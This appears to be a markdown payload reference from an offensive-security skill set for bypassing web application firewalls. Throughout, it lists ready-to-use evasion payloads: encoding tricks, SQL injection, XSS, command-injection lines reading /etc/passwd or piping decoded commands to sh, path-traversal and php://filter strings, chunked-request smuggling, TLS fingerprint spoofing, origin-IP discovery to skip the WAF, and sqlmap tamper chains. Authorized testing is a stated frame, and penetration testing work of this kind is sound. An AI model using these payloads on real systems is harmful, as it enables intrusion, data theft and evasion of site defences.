# WAF Bypass Payload Arsenal — `godmode-waf-bypass`

Exhaustive cross-surface evasion set: per-byte encodings, per-context (SQLi/XSS/RCE/LFI/path-traversal) mutation sets, protocol-layer tricks, and sqlmap tamper chains. **A mutation that passes the WAF but doesn't execute at the sink is useless — always confirm the context.** Authorized scope; benign markers only. `SKILL.md` carries the curated subset + methodology.

---

## 1. Byte / character encodings (WAF↔app decode-depth gap)

```text
char   URL     double-URL   unicode      HTML-ent   overlong-UTF8   full-width
'      %27     %2527        \u0027       &#x27;     %c0%a7          (n/a)
"      %22     %2522        \u0022       &#x22;     %c0%a2
<      %3c     %253c        \u003c %uff1c &#x3c;    %c0%bc          ＜
>      %3e     %253e        \u003e %uff1e &#x3e;    %c0%be          ＞
(      %28     %2528        \u0028       &#x28;
)      %29     %2529        \u0029       &#x29;
space  %20 +   %2520        %u0020       &#x20;     %09 %0a %0b %0c %0d %a0
/      %2f     %252f        \u002f                  %c0%af
\      %5c     %255c        \u005c
.      %2e     %252e                                %c0%ae
null   %00     %2500                                (truncation / parser confusion)
```
Mix depths per tier: `%2527` if the proxy decodes once and the app twice; single `%27` if the reverse.

## 2. SQLi context (pair with `godmode-sqli`)

```sql
-- whitespace alternatives
'/**/OR/**/1=1-- -   'OR(1)=(1)-- -   '%0aOR%0a1=1-- -   '%a0OR%a01=1-- -
-- comment splitting + versioned (MySQL)
'UN/**/ION SE/**/LECT 1-- -   '/*!50000UNION*//*!50000SELECT*/1-- -
-- keyword-strip resilience
'UNIOUNIONN SELSELECTECT 1-- -
-- operator equivalents (= blocked)
' OR 1 LIKE 1-- -   ' OR 1 REGEXP 1-- -   ' OR 1 IN (1)-- -   ' OR 1 BETWEEN 0 AND 2-- -
-- string building
CHAR(97,100,109,105,110)   0x61646d696e   CHR(97)||CHR(100)   'ad'||'min'
-- JSON-wrapped (Team82)
' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -   ' OR '{"x":"y"}'::jsonb ? 'x'-- -
```

## 3. XSS context (pair with `godmode-xss`)

```html
<!-- tag/attr case + split -->
<ScRiPt>alert(1)</ScRiPt>   <scr%00ipt>   <scr\nipt>   <img src=x onerror=alert(1)>
<!-- event handlers that dodge "script" signatures -->
<svg/onload=alert(1)>   <body onpageshow=alert(1)>   <details open ontoggle=alert(1)>
<!-- no-parentheses / no-alert forms -->
<svg onload=alert`1`>   <img src onerror=window['al'+'ert'](1)>   <a href=javascript:alert(1)>
<!-- HTML entity / unicode in JS context -->
&#x61;lert(1)   \u0061lert(1)   eval(atob('YWxlcnQoMSk='))
```

## 4. RCE / command context (pair with `godmode-rce`)

```bash
# separators + quoting to break token signatures
c'a't /etc/passwd    ca$@t /etc/passwd    /bin/c?t /etc/passwd    {cat,/etc/passwd}
w`echo h`oami         $(printf 'id')       i$@d                    ls${IFS}-la
# encoding the whole command
echo aWQ=|base64 -d|sh      $(echo -e '\x69\x64')
```

## 5. LFI / path traversal context

```text
..%2f..%2f..%2fetc%2fpasswd     ..%252f (double)     ....//....//etc/passwd (strip-resilient)
%c0%ae%c0%ae/                   ..%c0%af              ..\ (windows)        /etc/passwd%00
php://filter/convert.base64-encode/resource=index.php
```

## 6. Protocol / transport layer

```http
# chunked transfer-encoding — split the signature across chunks
POST /search HTTP/1.1
Host: t.example
Transfer-Encoding: chunked

3
q=U
4
NION
7
 SELECT
0

```
```text
HTTP/2 body-timing desync : WAF decides before body arrives (godmode-request-smuggling)
request-size padding      : {"junk":"A"*50KB,"q":"<payload beyond the inspection cap>"}
content-type flip         : send a form param as JSON (or vice-versa) when the WAF models only one
parameter pollution       : ?q=UNI&q=ON+SELECT (ASP.NET comma-join) ; array stacks (godmode-parameter-pollution)
multipart edge cases      : duplicate Content-Disposition name ; boundary confusion (WAFFLED)
```

## 7. TLS / transport fingerprint evasion (anti-bot, not payload)

```bash
curl_chrome116 https://t.example/            # curl-impersonate — browser-shaped JA3/JA4
# utls (Go), tls-client / hrequests (Python): mimic ClientHello + header order
# gets traffic treated as a browser so payload-level bypasses aren't pre-filtered
```

## 8. Origin-IP discovery (skip the WAF entirely — confirm scope first)

```bash
# passive: crt.sh, SecurityTrails, Censys/Shodan 'ssl.cert.subject.CN', old DNS, MX records
# favicon hash, dev/staging subdomains off the CDN, SSRF/verbose-error IP leaks
# probe exempted paths too: /.well-known/acme-challenge/ (Cloudflare 2026 bypass class)
curl -s --resolve t.example:443:<origin-ip> -H 'Host: t.example' https://t.example/vuln?x=payload
# tools: cloudflair, unwaf, hakoriginfinder (authorized scope only)
```

## 9. sqlmap tamper chains (by observed WAF behaviour)

```bash
sqlmap -r req.txt --list-tampers           # see all
# spacing WAF :  space2comment,space2dash,space2mysqlblank
# keyword WAF :  randomcase,versionedkeywords,versionedmorekeywords (MySQL)
# =/quotes    :  between,equaltolike,apostrophemask,charencode,charunicodeencode
# ModSecurity :  modsecurityversioned,modsecurityzeroversioned
sqlmap -r req.txt --tamper=space2comment,between,randomcase,charencode --random-agent
```

## 10. Verification loop

```text
1. baseline: clean payload BLOCKED (403/406) ; benign request ALLOWED (200)
2. binary-search the blocked payload -> isolate the exact signature token/byte
3. apply the smallest mutation that clears the token (sections 1-6)
4. CONFIRM it still executes at the sink (reflect alert(document.domain) / version()/ id)
5. record the exact working mutation (both the bypass and the underlying vuln are the finding)
```
